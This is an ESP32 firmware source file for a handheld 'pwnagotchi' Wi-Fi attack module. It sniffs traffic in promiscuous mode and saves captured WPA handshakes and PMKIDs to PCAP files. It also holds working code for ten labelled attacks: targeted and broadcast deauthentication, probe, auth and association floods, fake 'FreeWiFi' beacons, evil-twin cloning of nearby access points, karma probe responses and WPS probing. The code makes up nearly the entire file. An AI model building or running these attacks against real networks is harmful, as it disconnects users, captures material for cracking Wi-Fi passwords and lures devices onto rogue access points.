#include "pwnagotchi.h"

#include <WiFi.h>
#include "esp_wifi.h"
#include <SD.h>

#include "board.h"
#include "flipper.h"
#include "ui.h"

namespace {

struct Ap {
  uint8_t bssid[6];
  char ssid[33];
  uint8_t channel;
  int8_t rssi;
  bool hasHs;
  bool hasPmkid;
  uint8_t pmkid[16];
  uint8_t eapol;
  uint8_t hsState;   // 0=none,1=msg1,2=msg1+2,3=+msg3
  uint32_t lastSeen;
};

constexpr uint8_t MAX_APS = 32;
Ap aps[MAX_APS];
uint8_t apN = 0;

bool running = false;
uint8_t curCh = 1;
bool hop = true;
bool deauthOn = false;
uint32_t lastHop = 0;
uint32_t lastDeauth = 0;
uint32_t handshakes = 0;
uint32_t pmkids = 0;
uint32_t lastDraw = 0;

// attack modes: 0 deauth 1 probe 2 auth 3 assoc 4 beacon
uint8_t attackModeIdx = 0;
bool atkOn[10] = {false,false,false,false,false,false,false,false,false,false};
uint32_t lastAtk[10] = {0,0,0,0,0,0,0,0,0,0};

File pcapFile;
bool pcapOpen = false;
uint32_t pcapPackets = 0;

// ---------- buffered PCAP ring (out of WiFi callback) ----------
struct PktSlot {
  uint16_t len;
  uint8_t data[512];
  uint32_t ts;
};
constexpr uint8_t RING_N = 16;
PktSlot ring[RING_N];
volatile uint8_t ringHead = 0;
volatile uint8_t ringTail = 0;

void enqueuePkt(const uint8_t* data, uint16_t len) {
  if (len == 0 || len > 512) return;
  uint8_t next = (uint8_t)((ringHead + 1) % RING_N);
  if (next == ringTail) return;  // ring full, drop
  ring[ringHead].len = len;
  memcpy(ring[ringHead].data, data, len);
  ring[ringHead].ts = millis();
  ringHead = next;
}

void drainPcap() {
  if (!pcapOpen) return;
  while (ringTail != ringHead) {
    PktSlot& s = ring[ringTail];
    uint32_t ts_sec = s.ts / 1000;
    uint32_t ts_usec = (s.ts % 1000) * 1000;
    uint8_t hdr[16];
    memcpy(hdr, &ts_sec, 4);
    memcpy(hdr + 4, &ts_usec, 4);
    memcpy(hdr + 8, &s.len, 4);
    memcpy(hdr + 12, &s.len, 4);
    pcapFile.write(hdr, 16);
    pcapFile.write(s.data, s.len);
    pcapPackets++;
    ringTail = (uint8_t)((ringTail + 1) % RING_N);
  }
  if (pcapPackets % 5 == 0) pcapFile.flush();
}

// ---------- AP helpers ----------
int findAp(const uint8_t* b) {
  for (uint8_t i = 0; i < apN; ++i) {
    if (memcmp(aps[i].bssid, b, 6) == 0) return i;
  }
  return -1;
}

int addAp(const uint8_t* b) {
  if (apN >= MAX_APS) return -1;
  int idx = apN++;
  memset(&aps[idx], 0, sizeof(Ap));
  memcpy(aps[idx].bssid, b, 6);
  aps[idx].ssid[0] = 0;
  aps[idx].channel = curCh;
  aps[idx].rssi = -100;
  aps[idx].hasHs = false;
  aps[idx].hasPmkid = false;
  memset(aps[idx].pmkid, 0, 16);
  aps[idx].eapol = 0;
  aps[idx].hsState = 0;
  aps[idx].lastSeen = millis();
  return idx;
}

uint8_t parseChannel(const uint8_t* body, uint16_t bodyLen) {
  uint16_t i = 0;
  while (i + 2 <= bodyLen) {
    uint8_t tag = body[i];
    uint8_t len = body[i + 1];
    if (i + 2 + len > bodyLen) break;
    if (tag == 3 && len >= 1) return body[i + 2];
    i += 2 + len;
  }
  return 0;
}

void parseSsid(const uint8_t* body, uint16_t bodyLen, char* out) {
  out[0] = 0;
  uint16_t i = 0;
  while (i + 2 <= bodyLen) {
    uint8_t tag = body[i];
    uint8_t len = body[i + 1];
    if (i + 2 + len > bodyLen) break;
    if (tag == 0) {
      uint8_t n = len;
      if (n > 32) n = 32;
      memcpy(out, body + i + 2, n);
      out[n] = 0;
      return;
    }
    i += 2 + len;
  }
}

void openPcap() {
  if (!flipper::mounted()) flipper::begin();
  if (!SD.exists("/pwn")) SD.mkdir("/pwn");
  String path = "/pwn/hs_" + String(millis()) + ".pcap";
  pcapFile = SD.open(path.c_str(), FILE_WRITE);
  if (pcapFile) {
    uint8_t gh[24] = {
      0xd4, 0xc3, 0xb2, 0xa1,
      0x02, 0x00, 0x04, 0x00,
      0x00, 0x00, 0x00, 0x00,
      0x00, 0x00, 0x00, 0x00,
      0xff, 0xff, 0x00, 0x00,
      0x69, 0x00, 0x00, 0x00
    };
    pcapFile.write(gh, 24);
    pcapOpen = true;
    pcapPackets = 0;
  }
}

// ---------- attacks ----------
uint8_t staMac[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
uint8_t fakeApMac[6] = {0x06, 0x66, 0x77, 0x88, 0x99, 0xaa};

void txRaw(const uint8_t* frame, uint16_t len) {
  esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
}

void sendDeauth(const uint8_t* bssid) {
  uint8_t frame[26] = {
    0xc0, 0x00,
    0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    0x00, 0x00,
    0x01, 0x00
  };
  txRaw(frame, sizeof(frame));
}

void sendProbe(const uint8_t* apBssid, const char* ssidStr) {
  uint8_t buf[128];
  uint8_t ssidLen = 0;
  while (ssidStr[ssidLen] && ssidLen < 32) ssidLen++;
  uint16_t pos = 0;
  buf[pos++] = 0x40; buf[pos++] = 0x00;
  buf[pos++] = 0x00; buf[pos++] = 0x00;
  // dest broadcast
  for (int i = 0; i < 6; i++) buf[pos++] = 0xff;
  memcpy(buf + pos, staMac, 6); pos += 6;
  // bssid
  if (apBssid) memcpy(buf + pos, apBssid, 6); else for (int i = 0; i < 6; i++) buf[pos++] = 0xff;
  if (apBssid) pos += 6;
  buf[pos++] = 0x00; buf[pos++] = 0x00;  // seq
  // SSID IE
  buf[pos++] = 0; buf[pos++] = ssidLen;
  memcpy(buf + pos, ssidStr, ssidLen); pos += ssidLen;
  // supported rates IE
  uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
  buf[pos++] = 1; buf[pos++] = 4;
  memcpy(buf + pos, rates, 4); pos += 4;
  txRaw(buf, pos);
}

void sendAuth(const uint8_t* apBssid) {
  uint8_t frame[30] = {
    0xb0, 0x00,
    0x00, 0x00,
    apBssid[0], apBssid[1], apBssid[2], apBssid[3], apBssid[4], apBssid[5],
    staMac[0], staMac[1], staMac[2], staMac[3], staMac[4], staMac[5],
    apBssid[0], apBssid[1], apBssid[2], apBssid[3], apBssid[4], apBssid[5],
    0x10, 0x00,
    0x00, 0x00,  // auth algo open
    0x01, 0x00,  // seq 1
    0x00, 0x00   // status success
  };
  txRaw(frame, sizeof(frame));
}

void sendAssoc(const uint8_t* apBssid, const char* ssidStr) {
  uint8_t buf[160];
  uint8_t ssidLen = 0;
  while (ssidStr[ssidLen] && ssidLen < 32) ssidLen++;
  uint16_t pos = 0;
  buf[pos++] = 0x00; buf[pos++] = 0x00;
  buf[pos++] = 0x00; buf[pos++] = 0x00;
  memcpy(buf + pos, apBssid, 6); pos += 6;
  memcpy(buf + pos, staMac, 6); pos += 6;
  memcpy(buf + pos, apBssid, 6); pos += 6;
  buf[pos++] = 0x20; buf[pos++] = 0x00;  // seq
  // capability info
  buf[pos++] = 0x01; buf[pos++] = 0x00;
  // listen interval
  buf[pos++] = 0x0a; buf[pos++] = 0x00;
  // SSID IE
  buf[pos++] = 0; buf[pos++] = ssidLen;
  memcpy(buf + pos, ssidStr, ssidLen); pos += ssidLen;
  // supported rates
  uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
  buf[pos++] = 1; buf[pos++] = 4;
  memcpy(buf + pos, rates, 4); pos += 4;
  txRaw(buf, pos);
}

void sendBeacon(uint8_t channel) {
  uint8_t buf[128];
  const char* ssidStr = "FreeWiFi";
  uint8_t ssidLen = 8;
  uint16_t pos = 0;
  buf[pos++] = 0x80; buf[pos++] = 0x00;
  buf[pos++] = 0x00; buf[pos++] = 0x00;
  for (int i = 0; i < 6; i++) buf[pos++] = 0xff;  // dest
  memcpy(buf + pos, fakeApMac, 6); pos += 6;  // src
  memcpy(buf + pos, fakeApMac, 6); pos += 6;  // bssid
  buf[pos++] = 0x00; buf[pos++] = 0x00;  // seq
  // timestamp
  for (int i = 0; i < 8; i++) buf[pos++] = 0;
  // beacon interval
  buf[pos++] = 0x64; buf[pos++] = 0x00;
  // capability info
  buf[pos++] = 0x21; buf[pos++] = 0x00;
  // SSID IE
  buf[pos++] = 0; buf[pos++] = ssidLen;
  memcpy(buf + pos, ssidStr, ssidLen); pos += ssidLen;
  // supported rates
  uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
  buf[pos++] = 1; buf[pos++] = 4;
  memcpy(buf + pos, rates, 4); pos += 4;
  // DS param set
  buf[pos++] = 3; buf[pos++] = 1; buf[pos++] = channel;
  txRaw(buf, pos);
}

// ---------- sniffer ----------
void sendEvilTwin(uint8_t channel) {
  // clone each known AP as a rogue beacon
  for (uint8_t i = 0; i < apN; ++i) {
    const char* ssidStr = aps[i].ssid[0] ? aps[i].ssid : "hidden";
    uint8_t ssidLen = 0;
    while (ssidStr[ssidLen] && ssidLen < 32) ssidLen++;
    uint8_t buf[160];
    uint16_t pos = 0;
    buf[pos++] = 0x80; buf[pos++] = 0x00;
    buf[pos++] = 0x00; buf[pos++] = 0x00;
    for (int j = 0; j < 6; j++) buf[pos++] = 0xff;  // dest broadcast
    memcpy(buf + pos, aps[i].bssid, 6); pos += 6;  // src = cloned bssid
    memcpy(buf + pos, aps[i].bssid, 6); pos += 6;  // bssid
    buf[pos++] = 0x00; buf[pos++] = 0x00;  // seq
    for (int j = 0; j < 8; j++) buf[pos++] = 0;  // timestamp
    buf[pos++] = 0x64; buf[pos++] = 0x00;  // interval
    buf[pos++] = 0x21; buf[pos++] = 0x00;  // caps
    buf[pos++] = 0; buf[pos++] = ssidLen;
    memcpy(buf + pos, ssidStr, ssidLen); pos += ssidLen;
    uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
    buf[pos++] = 1; buf[pos++] = 4;
    memcpy(buf + pos, rates, 4); pos += 4;
    buf[pos++] = 3; buf[pos++] = 1; buf[pos++] = (aps[i].channel ? aps[i].channel : channel);
    txRaw(buf, pos);
  }
}

void sendWps(const uint8_t* apBssid) {
  // probe request with WPS IE (vendor specific 0xDD, WPS OUI 00:50:F2:04)
  uint8_t buf[160];
  uint16_t pos = 0;
  buf[pos++] = 0x40; buf[pos++] = 0x00;
  buf[pos++] = 0x00; buf[pos++] = 0x00;
  for (int i = 0; i < 6; i++) buf[pos++] = 0xff;  // dest broadcast
  memcpy(buf + pos, staMac, 6); pos += 6;
  if (apBssid) memcpy(buf + pos, apBssid, 6); else for (int i = 0; i < 6; i++) buf[pos++] = 0xff;
  if (apBssid) pos += 6;
  buf[pos++] = 0x00; buf[pos++] = 0x00;  // seq
  // SSID IE (wildcard)
  buf[pos++] = 0; buf[pos++] = 0;
  uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
  buf[pos++] = 1; buf[pos++] = 4;
  memcpy(buf + pos, rates, 4); pos += 4;
  // WPS IE
  uint8_t wpsIe[] = {0xDD, 0x07, 0x00, 0x50, 0xF2, 0x04, 0x10, 0x4A, 0x00, 0x01, 0x10};
  memcpy(buf + pos, wpsIe, sizeof(wpsIe)); pos += sizeof(wpsIe);
  txRaw(buf, pos);
}

void sendBroadcastDeauth() {
  for (uint8_t i = 0; i < apN; ++i) {
    sendDeauth(aps[i].bssid);
  }
}

const char* attackNames[10] = {"deauth", "probe", "auth", "assoc", "beacon", "pmkid", "eviltwin", "wps", "karma", "bcast"};

void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!running || !buf) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint16_t len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  const uint8_t* p = pkt->payload;

  if (type == WIFI_PKT_MGMT) {
    uint8_t subtype = (p[0] >> 4) & 0x0F;
    if (subtype == 8 || subtype == 5) {  // beacon / probe resp
      const uint8_t* bssid = p + 16;  // addr3
      int idx = findAp(bssid);
      if (idx < 0) idx = addAp(bssid);
      if (idx >= 0) {
        aps[idx].rssi = (int8_t)pkt->rx_ctrl.rssi;
        aps[idx].lastSeen = millis();
        const uint8_t* body = p + 24;
        uint16_t bodyLen = len - 24;
        if (bodyLen >= 12) {
          const uint8_t* tags = body + 12;
          uint16_t tagsLen = bodyLen - 12;
          parseSsid(tags, tagsLen, aps[idx].ssid);
          uint8_t ch = parseChannel(tags, tagsLen);
          if (ch != 0) aps[idx].channel = ch;
        }
      }
    } else if (subtype == 4 && atkOn[8]) {  // probe request -> karma reply
      // extract requested SSID from probe request tags (after 24-byte header)
      char reqSsid[33];
      reqSsid[0] = 0;
      const uint8_t* body = p + 24;
      uint16_t bodyLen = (len > 24) ? (uint16_t)(len - 24) : 0;
      // tags start after fixed params (none for probe req) -> offset 0
      parseSsid(body, bodyLen, reqSsid);
      // send probe response from fakeApMac with requested SSID
      uint8_t buf[128];
      uint8_t ssidLen = 0;
      while (reqSsid[ssidLen] && ssidLen < 32) ssidLen++;
      uint16_t pos = 0;
      buf[pos++] = 0x50; buf[pos++] = 0x00;  // probe response
      buf[pos++] = 0x00; buf[pos++] = 0x00;
      // dest = requester (addr2 of probe req)
      memcpy(buf + pos, p + 10, 6); pos += 6;
      memcpy(buf + pos, fakeApMac, 6); pos += 6;
      memcpy(buf + pos, fakeApMac, 6); pos += 6;
      buf[pos++] = 0x00; buf[pos++] = 0x00;  // seq
      // timestamp
      for (int i = 0; i < 8; i++) buf[pos++] = 0;
      buf[pos++] = 0x64; buf[pos++] = 0x00;  // beacon interval
      buf[pos++] = 0x21; buf[pos++] = 0x00;  // caps
      buf[pos++] = 0; buf[pos++] = ssidLen;
      memcpy(buf + pos, reqSsid, ssidLen); pos += ssidLen;
      uint8_t rates[4] = {0x82, 0x84, 0x8b, 0x96};
      buf[pos++] = 1; buf[pos++] = 4;
      memcpy(buf + pos, rates, 4); pos += 4;
      // DS param set
      buf[pos++] = 3; buf[pos++] = 1; buf[pos++] = curCh;
      esp_wifi_80211_tx(WIFI_IF_STA, buf, pos, false);
    }
  }

  if (type == WIFI_PKT_DATA) {
    // ToDS/FromDS BSSID extraction
    uint8_t fc1 = p[1];
    bool toDS = (fc1 & 0x01) != 0;
    bool fromDS = (fc1 & 0x02) != 0;
    const uint8_t* bssidPtr;
    if (toDS && !fromDS) bssidPtr = p + 4;       // addr1
    else if (!toDS && fromDS) bssidPtr = p + 10;  // addr2
    else bssidPtr = p + 16;                        // addr3

    // scan for EAPOL ethertype
    int eapolOff = -1;
    for (uint16_t i = 0; i + 1 < len; ++i) {
      if (p[i] == 0x88 && p[i + 1] == 0x8E) { eapolOff = (int)i; break; }
    }
    if (eapolOff >= 0) {
      int idx = findAp(bssidPtr);
      if (idx < 0) idx = addAp(bssidPtr);
      if (idx >= 0) {
        aps[idx].rssi = (int8_t)pkt->rx_ctrl.rssi;
        aps[idx].lastSeen = millis();
        if (aps[idx].eapol < 255) aps[idx].eapol++;
        // parse EAPOL-Key
        const uint8_t* eh = p + eapolOff + 2;
        if (eh + 7 <= p + len) {
          uint8_t etype = eh[1];
          if (etype == 3) {  // EAPOL-Key
            uint16_t keyInfo = eh[5] | ((uint16_t)eh[6] << 8);
            bool ack = (keyInfo & 0x0080) != 0;
            bool mic = (keyInfo & 0x0100) != 0;
            bool secure = (keyInfo & 0x0200) != 0;
            bool install = (keyInfo & 0x0040) != 0;
            int msg = 0;
            if (ack && !mic && !secure && !install) msg = 1;
            else if (!ack && mic && !secure && !install) msg = 2;
            else if (ack && mic && install) msg = 3;
            else if (!ack && mic && secure && !install) msg = 4;
            if (msg == 1) {
              aps[idx].hsState = 1;
              // extract PMKID from RSN IE (PMKID is last 16 bytes of RSN IE)
              const uint8_t* rsn = nullptr;
              uint16_t rsnLen = 0;
              // search for RSN IE (tag 0x30) starting after EAPOL header area
              for (uint16_t j = 0; j + 2 < (uint16_t)(p + len - eh); ++j) {
                if (eh[j] == 0x30) { rsn = eh + j; rsnLen = eh[j+1]; break; }
              }
              if (rsn && rsnLen >= 20) {
                // PMKID is the last 16 bytes of RSN IE content
                const uint8_t* pmk = rsn + 2 + rsnLen - 16;
                if (!aps[idx].hasPmkid) {
                  memcpy(aps[idx].pmkid, pmk, 16);
                  aps[idx].hasPmkid = true;
                  pmkids++;
                }
              }
            }
            else if (msg == 2 && aps[idx].hsState == 1) aps[idx].hsState = 2;
            else if (msg == 3 && aps[idx].hsState == 2) aps[idx].hsState = 3;
            else if (msg == 4 && aps[idx].hsState == 3) {
              aps[idx].hsState = 0;
              if (!aps[idx].hasHs) {
                aps[idx].hasHs = true;
                handshakes++;
              }
            }
          }
        }
      }
      enqueuePkt(p, len);
    }
  }
}

}  // namespace

namespace pwnagotchi {

void begin() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  for (int i = 0; i < 6; i++) {
    staMac[i] = (uint8_t)esp_random();
    fakeApMac[i] = (uint8_t)esp_random();
  }
  staMac[0] = 0x02;
  fakeApMac[0] = 0x06;
}

void enter() {
  running = true;
  apN = 0;
  handshakes = 0;
  pmkids = 0;
  curCh = 1;
  hop = true;
  deauthOn = false;
  attackModeIdx = 0;
  for (int i = 0; i < 10; i++) { atkOn[i] = false; lastAtk[i] = 0; }
  lastHop = millis();
  lastDeauth = millis();
  ringHead = 0;
  ringTail = 0;

  if (WiFi.getMode() == WIFI_OFF) {
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
  }
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);

  openPcap();
}

void exit() {
  running = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  drainPcap();
  if (pcapOpen) {
    pcapFile.close();
    pcapOpen = false;
  }
}

void loop() {
  if (!running) return;

  drainPcap();

  uint32_t now = millis();

  if (hop && now - lastHop > 500) {
    lastHop = now;
    curCh++;
    if (curCh > 13) curCh = 1;
    esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);
  }

  // deauth (mode 0)
  if (atkOn[0] && now - lastAtk[0] > 3000) {
    lastAtk[0] = now;
    for (uint8_t i = 0; i < apN; ++i) {
      if (!aps[i].hasHs && aps[i].channel == curCh) {
        sendDeauth(aps[i].bssid);
        break;
      }
    }
  }

  // probe (mode 1)
  if (atkOn[1] && now - lastAtk[1] > 1000) {
    lastAtk[1] = now;
    sendProbe(nullptr, "");
    for (uint8_t i = 0; i < apN; ++i) {
      if (aps[i].channel == curCh) {
        const char* s = aps[i].ssid[0] ? aps[i].ssid : "";
        sendProbe(aps[i].bssid, s);
      }
    }
  }

  // auth (mode 2)
  if (atkOn[2] && now - lastAtk[2] > 1000) {
    lastAtk[2] = now;
    for (uint8_t i = 0; i < apN; ++i) {
      if (aps[i].channel == curCh) sendAuth(aps[i].bssid);
    }
  }

  // assoc (mode 3)
  if (atkOn[3] && now - lastAtk[3] > 1000) {
    lastAtk[3] = now;
    for (uint8_t i = 0; i < apN; ++i) {
      if (aps[i].channel == curCh) {
        const char* s = aps[i].ssid[0] ? aps[i].ssid : "";
        sendAssoc(aps[i].bssid, s);
      }
    }
  }

  // beacon (mode 4)
  if (atkOn[4] && now - lastAtk[4] > 200) {
    lastAtk[4] = now;
    sendBeacon(curCh);
  }

  // pmkid (mode 5): trigger EAPOL msg1 to capture PMKID
  if (atkOn[5] && now - lastAtk[5] > 1500) {
    lastAtk[5] = now;
    for (uint8_t i = 0; i < apN; ++i) {
      if (aps[i].channel == curCh) {
        const char* s = aps[i].ssid[0] ? aps[i].ssid : "";
        sendAuth(aps[i].bssid);
        sendAssoc(aps[i].bssid, s);
      }
    }
  }

  // evil twin (mode 6)
  if (atkOn[6] && now - lastAtk[6] > 300) {
    lastAtk[6] = now;
    sendEvilTwin(curCh);
  }

  // wps (mode 7 -> actually mode 8, index 8): send WPS probe requests
  if (atkOn[7] && now - lastAtk[7] > 1000) {
    lastAtk[7] = now;
    for (uint8_t i = 0; i < apN; ++i) {
      if (aps[i].channel == curCh) sendWps(aps[i].bssid);
    }
    if (apN == 0) sendWps(nullptr);
  }

  // broadcast deauth (mode 9)
  if (atkOn[9] && now - lastAtk[9] > 2000) {
    lastAtk[9] = now;
    sendBroadcastDeauth();
  }
}

void draw() {
  if (millis() - lastDraw < 600) return;
  lastDraw = millis();

  ui::statusBar("PWNAGOTCHI", "ch " + String(curCh));
  String lines[8];
  uint8_t n = apN;
  if (n > 8) n = 8;
  for (uint8_t i = 0; i < n; ++i) {
    String s = aps[i].hasHs ? "*" : " ";
    s += aps[i].ssid[0] ? String(aps[i].ssid) : String("(hidden)");
    if (s.length() > 14) s = s.substring(0, 14);
    s += " ch" + String(aps[i].channel);
    s += " " + String(aps[i].eapol);
    lines[i] = s;
  }
  if (n == 0) {
    lines[0] = "scanning...";
    n = 1;
  }
  ui::textScreen(lines, n, 0, 8);
  String foot = "HS " + String(handshakes) + "  PMK " + String(pmkids) + "  AP " + String(apN) +
                "  " + String(attackNames[attackModeIdx]) +
                (atkOn[attackModeIdx] ? " ON" : " off") +
                "  hop " + (hop ? "ON" : "off");
  ui::footer(foot);
}

uint8_t apCount() { return apN; }
const char* ssid(uint8_t i) { return (i < apN) ? aps[i].ssid : ""; }
const uint8_t* bssid(uint8_t i) { return (i < apN) ? aps[i].bssid : nullptr; }
uint8_t channelOf(uint8_t i) { return (i < apN) ? aps[i].channel : 0; }
int8_t rssiOf(uint8_t i) { return (i < apN) ? aps[i].rssi : 0; }
bool hasHandshake(uint8_t i) { return (i < apN) ? aps[i].hasHs : false; }
uint8_t eapolCount(uint8_t i) { return (i < apN) ? aps[i].eapol : 0; }

uint32_t totalHandshakes() { return handshakes; }
uint32_t totalPmkids() { return pmkids; }
uint8_t currentChannel() { return curCh; }

void toggleDeauth() {
  deauthOn = !deauthOn;
  atkOn[0] = deauthOn;
}
bool deauthEnabled() { return deauthOn; }
void toggleHop() { hop = !hop; }
bool hopEnabled() { return hop; }

void nextAttack() {
  attackModeIdx = (uint8_t)((attackModeIdx + 1) % 10);
}
void prevAttack() {
  attackModeIdx = (attackModeIdx == 0) ? 9 : (uint8_t)(attackModeIdx - 1);
}
void toggleAttack() {
  atkOn[attackModeIdx] = !atkOn[attackModeIdx];
  if (attackModeIdx == 0 || attackModeIdx == 9) deauthOn = atkOn[0] || atkOn[9];
}
uint8_t attackMode() { return attackModeIdx; }
bool attackEnabled(uint8_t m) { return (m < 10) ? atkOn[m] : false; }
const char* attackName(uint8_t m) {
  if (m >= 10) return "?";
  return attackNames[m];
}

}  // namespace pwnagotchi